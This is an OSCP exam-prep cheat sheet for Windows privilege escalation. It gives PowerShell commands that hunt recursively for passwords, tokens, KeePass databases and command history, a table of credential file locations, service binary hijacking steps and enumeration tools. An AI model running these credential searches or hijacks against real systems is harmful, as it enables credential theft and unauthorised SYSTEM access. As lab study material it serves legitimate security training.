# 🪟 Windows Privilege Escalation – OSCP Lab Cheat Sheet

> Checklist-style workflow for searching credentials & privilege escalation paths — use immediately after gaining a shell.

---

## 🔎 Search for Sensitive Files (PowerShell)

> Run from multiple locations → C:\Users\ → C:\ → specific app folders

```powershell
Get-ChildItem -Recurse -File | Select-String -Pattern "password","secret","key","token","connection","admin","user"
```

```powershell
Get-ChildItem -Recurse -Include *.txt,*.ini,*.xml,*.json,*.config,*.ps1,*.bat,*.cmd -File |
Select-String -Pattern "pass","pwd","secret","token"
```

Search known user:

```powershell
Get-ChildItem -Path C:\Users\dave\ -Include *.txt,*.pdf,*.xls*,*.doc* -File -Recurse -ErrorAction SilentlyContinue
```

Look for XAMPP creds:

```powershell
Get-ChildItem -Path C:\xampp -Include *.txt,*.ini -File -Recurse -ErrorAction SilentlyContinue
```

Keepass DB search:

```powershell
Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue
```

Transcript Logs:

```powershell
Get-ChildItem -Path C:\ -Recurse -Filter *transcript* -ErrorAction SilentlyContinue
```

---

## 🗂️ MUST-Check Credential Locations

| Location | File / Secret Type | Frequency (OSCP likelihood) |
|----------|-------------------|----------------------------|
| `C:\inetpub\wwwroot\` | web.config → SQL creds | ⭐⭐⭐⭐☆ |
| `C:\Windows\Panther\` <br> `C:\Windows\System32\sysprep\` | unattend.xml → Local admin creds | ⭐⭐⭐⭐⭐ |
| `C:\Windows\Temp\` | Plain-text creds in scripts | ⭐⭐⭐⭐☆ |
| `C:\ProgramData\` | service creds config.ini | ⭐⭐⭐☆☆ |
| `C:\Program Files\` / x86 | settings.xml | ⭐⭐⭐☆☆ |
| Users Desktop/Documents | password.txt | ⭐⭐⭐⭐☆ |
| PowerShell ReadLine history | credentials used earlier | ⭐⭐⭐⭐☆ |
| Winlogon registry | Auto-login credentials | ⭐⭐☆☆☆ |

---

## 🎯 Credential File Names to Hunt

```
web.config
config.php
db.php
database.php
settings.ini
config.ini
service.cfg
password.txt
credentials.xml
settings.json
unattend.xml
sysprep.inf
*.ps1
*.bat
*.cmd
```

---

## 📜 Logs for Credentials (3 Levels Check)

### 1️⃣ PowerShell History

```powershell
type %AppData%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

### 2️⃣ Script Block Logging

```
eventvwr.msc →
Applications & Services Logs →
Microsoft → Windows → PowerShell → Operational →
Event ID 4104
```

### 3️⃣ Transcript Files

```powershell
Get-ChildItem -Recurse -Filter *transcript*
```

---

## 🛠️ Service Binary Hijacking — **Core OSCP Technique**

### List running services

```powershell
Get-CimInstance -Class win32_service |
Select Name,State,PathName | Where {$_.State -eq 'Running'}
```

> Look for **non-System32** paths → weaker permissions

### Check write permissions

```powershell
icacls "C:\xampp\apache\bin\httpd.exe"
```

🔥 Vulnerable if you see:
- `(F)` → Full Control
- `(M)` → Modify
- `(W)` → Write  
→ on **binary OR parent folder** (replace allowed)

---

### Restart to trigger service

```powershell
net stop <servicename>
net start <servicename>
```

If it’s **Auto-start**:

```powershell
shutdown /r /t 0
```

Verify privileges:

```powershell
Get-LocalGroupMember Administrators
```

---

## ⚡ Automated Tools

```powershell
. .\PowerUp.ps1
Invoke-AllChecks
Get-ModifiableServiceFile
```

Also use:

- `winPEASx64.exe`
- `accesschk.exe`

---

## 🧩 Additional PrivEsc Tricks

| Technique | Quick Check |
|---------|-------------|
| AlwaysInstallElevated | `reg query HKCU/HKLM` |
| Unquoted Service Paths | `Get-CimInstance win32_service` |
| Saved Credentials | `cmdkey /list` |
| RDP saved creds | search `*.rdp` |
| SeImpersonate Priv | PrintSpoofer / JuicyPotato |
| DLL Hijacking | writable folders in Program Files |

---

## 🚀 Exam Workflow (OSCP)

✔ Loot configs → find creds  
✔ PS logging → creds  
✔ Service hijacking → SYSTEM  
✔ Screenshot proof  
✔ Document commands for report

→ When stuck, run PowerUp/winPEAS and review again.

---

**Final Goal → SYSTEM 🏆**
